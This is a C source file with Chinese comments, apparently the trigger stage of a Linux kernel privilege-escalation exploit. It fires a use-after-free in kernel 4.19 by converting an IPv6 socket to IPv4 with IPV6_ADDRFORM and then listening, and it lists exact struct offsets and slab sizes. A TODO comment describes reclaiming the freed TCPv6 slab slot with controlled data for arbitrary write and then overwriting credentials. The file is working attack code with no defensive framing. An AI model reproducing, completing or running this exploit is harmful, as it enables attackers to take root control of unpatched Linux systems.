/* uaf_143466.c — CVE-2026-143466 触发骨架：IPV6_ADDRFORM → pinet6 UAF
 *
 * 原理（V4bel/UAR）：
 *   IPV6_ADDRFORM 把 IPv6 socket 转成 IPv4 后再 listen，
 *   子 socket 继承父的 pinet6（ipv6_pinfo*），父释放后
 *   IPv6 清理路径（ipv6_sock_mc_close / ipv6_destroy_sock / inet6_destroy_sock）
 *   读写已释放的 ipv6_pinfo。
 *
 * 4.19.191 实测锚点（zyb419_uar_offsets.h）：
 *   inet_sock.pinet6        = 0x2d0  —— 命门（紧跟 sizeof.sock=0x2d0，首成员后第一个）
 *   tcp6_sock.inet6         = 0x848  —— ipv6_pinfo 在 tcp6_sock 尾部
 *   sizeof.tcp6_sock        = 0x8e8 (2280B, "TCPv6" proto slab)
 *   sizeof.ipv6_pinfo       = 0xa0 (160B)
 *   ipv6_pinfo.ipv6_mc_list = 0x60   —— 清理路径读写点
 *   ipv6_pinfo.ipv6_fl_list = 0x70   —— 清理路径读写点
 *   ipv6_pinfo.opt          = 0x78   —— ipv6_txoptions*
 *   ipv6_pinfo.pktoptions   = 0x80   —— 残留 skb*
 *   ipv6_pinfo.rxpmtu       = 0x88   —— 残留 skb*
 *
 * 堆约束：UAF 对象是 tcp6_sock 尾部（"TCPv6" 专用 slab，2280B），
 *   占位需新 TCPv6 socket 或同 slab 对象。
 */
#include "uar.h"

#ifndef IPV6_ADDRFORM
#define IPV6_ADDRFORM 1
#endif

/* 触发：IPv6 socket → IPV6_ADDRFORM 转 IPv4 → listen（非法角色转换） */
static int trigger_addrform(uint16_t port)
{
    int fd;
    struct sockaddr_in6 a6 = {
        .sin6_family = AF_INET6,
        .sin6_port = htons(port),
        .sin6_addr = IN6ADDR_LOOPBACK_INIT,
    };
    int af_inet = AF_INET;

    fd = socket(AF_INET6, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (bind(fd, (struct sockaddr *)&a6, sizeof(a6)) < 0) goto err;

    /* ★ 核心：把 IPv6 socket 转成 IPv4（sk_family=PF_INET，但 pinet6 仍留） */
    if (setsockopt(fd, IPPROTO_IPV6, IPV6_ADDRFORM, &af_inet, sizeof(af_inet)) < 0) {
        UAR_LOG("IPV6_ADDRFORM 失败: %s（4.19 源码 ipv6_sockglue.c:171 有此分支）", strerror(errno));
        goto err;
    }

    /* 已转族的 socket 再 listen —— 子 socket 继承 pinet6 */
    if (listen(fd, 8) < 0) goto err;

    UAR_LOG("143466 触发已发射：ADDRFORM→listen，pinet6=%#lx 悬挂",
            (unsigned long)UAR_OFF_INET_SOCK__PINET6);
    return fd;
err:
    close(fd);
    return -1;
}

/* TODO(移植核心)：在子 socket 被 accept/丢弃后，父 socket close 触发
 * inet6_destroy_sock() 清理 ipv6_pinfo（mc_list/fl_list/opt/pktoptions）。
 * 期间用 TCPv6 socket 重占 2280B 槽位，把 ipv6_pinfo 区域（偏移 0x848 起）
 * 换成受控数据 → 清理路径对受控指针做 list_del / kfree_skb → 任意写/任意释放。
 * 4.19 特有：STATIC_USERMODEHELPER=y 锁死 modprobe_path 路线，
 * 落地改走 cred 直写（见 land_cred.c）。 */

int uar_trigger_143466(void)
{
    int fd;
    UAR_LOG("143466 触发开始：pinet6 UAF（tcp6_sock @ TCPv6 slab）");
    uar_pin_cpu(1);

    fd = trigger_addrform(41930);
    if (fd < 0) return -1;

    /* 子连接打进来（触发 reqsk 队列 + 子 socket 创建） */
    int cfd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a4 = {
        .sin_family = AF_INET,
        .sin_port = htons(41930),
        .sin_addr.s_addr = htonl(INADDR_LOOPBACK),
    };
    if (cfd >= 0) {
        connect(cfd, (struct sockaddr *)&a4, sizeof(a4));
        /* accept 后 close 父 → inet6_destroy_sock 清理 UAF 的 ipv6_pinfo */
        int afd = accept(fd, NULL, NULL);
        if (afd >= 0) close(afd);
        close(cfd);
    }
    close(fd); /* ★ 释放点：pinet6 悬挂，清理路径待重占 */
    return 0;
}
